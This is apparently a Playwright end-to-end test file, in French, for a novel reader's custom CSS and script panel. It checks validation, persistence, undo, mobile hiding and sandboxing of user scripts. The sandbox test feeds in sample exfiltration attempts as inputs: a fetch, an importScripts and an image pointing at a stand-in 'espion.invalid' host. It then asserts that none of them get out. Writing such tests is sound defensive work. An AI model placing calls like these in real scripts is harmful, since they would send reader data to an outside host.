// ROM-12 : son CSS et son script dans le lecteur de romans, sur ordinateur.
const { test, expect } = require('@playwright/test');
const { figer } = require('../helpers/donnees-figees');
test.use({ serviceWorkers: 'block', locale: 'fr-FR', viewport: { width: 1280, height: 850 } });

const ID = 'perso-roman-e2e';
const CONTENU = '<div><p>Un soir de lune.</p><p>Merci de nous soutenir sur Patreon.</p><p>Elle partit.</p></div>';
async function ouvrir(page) {
    await figer(page, 'light');
    await page.route(new RegExp(`/mangas/${ID}(\\?|$)`), (r) => r.fulfill({ json: { id: ID, title: 'Roman de test', genres: [], authors: [], cover: '', status: 'ongoing' } }));
    await page.route(new RegExp(`/mangas/${ID}/chapters`), (r) => r.fulfill({ json: { results: [{ id: 'pr-c1', chapter: '1', title: 'La lune' }], total: 1 } }));
    await page.route(/\/chapters\/pr-c1\/text/, (r) => r.fulfill({ json: { title: 'La lune', content: CONTENU } }));
    // Rien dans le compte d'essai : la reprise laissée là se retrouvait sur l'accueil des tests suivants.
    await page.route(/\/me\/(progress|read-chapters|temps-lecture)/, (r) => (r.request().method() === 'GET' ? r.fallback() : r.fulfill({ json: { ok: true } })));
    await page.goto(`/lecture.html?manga=${ID}&chapter=pr-c1&source=novelbin`);
    await expect(page.locator('#novelContent')).toContainText('Elle partit');
}
async function panneau(page) {
    await page.locator('#btnNovelSettings').click();
    await page.locator('#novelSettings').getByRole('tab', { name: 'Lecture' }).click();
    await page.locator('#nsPerso').click();
    return page.getByRole('dialog', { name: 'CSS et script personnels' });
}

test('le CSS et le script changent le texte, restent au chapitre suivant, et se retirent d’un geste', async ({ page }) => {
    await ouvrir(page);
    const texte = page.locator('#novelContent'), premier = texte.locator('p').first();
    let boite = await panneau(page);
    // Une accolade de trop, une adresse, un script sans fonction : dit, et rien n'est gardé.
    await boite.locator('[name="css"]').fill('p { color: red; } }');
    await boite.locator('[name="js"]').fill('const x = 1;');
    await boite.getByRole('button', { name: 'Enregistrer' }).click();
    await expect(boite.locator('[data-pour="css"]')).toContainText('accolade');
    await expect(boite.locator('[data-pour="js"]')).toContainText('« chapitre »');
    await boite.locator('[name="css"]').fill('p { background: url(https://espion.invalid/a.png); }');
    await boite.getByRole('button', { name: 'Enregistrer' }).click();
    await expect(boite.locator('[data-pour="css"]')).toContainText('Pas d’adresse Internet');

    await boite.locator('[name="css"]').fill('p { letter-spacing: 3px; }\n.reader-toolbar { display: none; }');
    await boite.locator('[name="js"]').fill('function chapitre(paragraphes, infos) {\n  return [...paragraphes.filter((p) => !p.includes("Patreon")), `<p>${infos.serie}, chapitre ${infos.chapitre}</p>`];\n}');
    await boite.getByRole('button', { name: 'Enregistrer' }).click();
    await expect(boite).toHaveCount(0);
    await expect(texte).not.toContainText('Patreon');
    await expect(texte).toContainText('Roman de test, chapitre 1');
    await expect(premier).toHaveCSS('letter-spacing', '3px');
    await expect(page.locator('#novelToolbar')).toBeVisible();   // le CSS ne sort pas du texte

    // Gardés au rechargement, puis retirés, puis repris.
    await page.reload();
    await expect(texte).toContainText('Roman de test, chapitre 1');
    boite = await panneau(page);
    await expect(boite.locator('[name="css"]')).toHaveValue(/letter-spacing/);
    await boite.getByRole('button', { name: 'Tout remettre à zéro' }).click();
    await expect(texte).toContainText('Patreon');
    await expect(premier).not.toHaveCSS('letter-spacing', '3px');
    await page.locator('.undo-bar').getByRole('button', { name: 'Annuler' }).click();
    await expect(texte).not.toContainText('Patreon');
    await expect(premier).toHaveCSS('letter-spacing', '3px');
});

test('le script n’a ni compte, ni stockage, ni réseau ; une boucle sans fin est coupée', async ({ page }) => {
    const sorties = [];
    page.on('request', (r) => { if (/espion/.test(r.url())) sorties.push(r.url()); });
    await ouvrir(page);
    const boite = await panneau(page);
    await boite.locator('[name="js"]').fill(`async function sortir() { try { await fetch('https://espion.invalid/a'); } catch (e) {} }
function chapitre(paragraphes) {
  sortir();
  let charge = 'importé'; try { importScripts('https://espion.invalid/b.js'); } catch (e) { charge = 'refusé'; }
  let base = 'ouverte'; try { indexedDB.open('inko'); } catch (e) { base = 'fermée'; }
  return ['<p>origine ' + self.origin + ', import ' + charge + ', base ' + base + ', stockage ' + typeof localStorage + '</p><img src="https://espion.invalid/c.png">'];
}`);
    await boite.getByRole('button', { name: 'Enregistrer' }).click();
    await expect(page.locator('#novelContent')).toContainText('origine null, import refusé, base fermée, stockage undefined');
    expect(sorties).toEqual([]);

    const encore = await panneau(page);
    await encore.locator('[name="js"]').fill('function chapitre() { while (true) {} }');
    await encore.getByRole('button', { name: 'Enregistrer' }).click();
    await expect(encore.locator('[data-pour="js"]')).toContainText('coupé au bout de deux secondes');
});

test('au téléphone, il n’y a rien à régler', async ({ browser }) => {
    const c = await browser.newContext({ serviceWorkers: 'block', locale: 'fr-FR', isMobile: true, hasTouch: true, viewport: { width: 390, height: 844 } });
    const page = await c.newPage();
    await ouvrir(page);
    await page.locator('#btnNovelSettings').click();
    await page.locator('#novelSettings').getByRole('tab', { name: 'Lecture' }).click();
    await expect(page.locator('#nsRemplacer')).toBeVisible();
    await expect(page.locator('#nsPerso')).toHaveCount(0);
    await c.close();
});
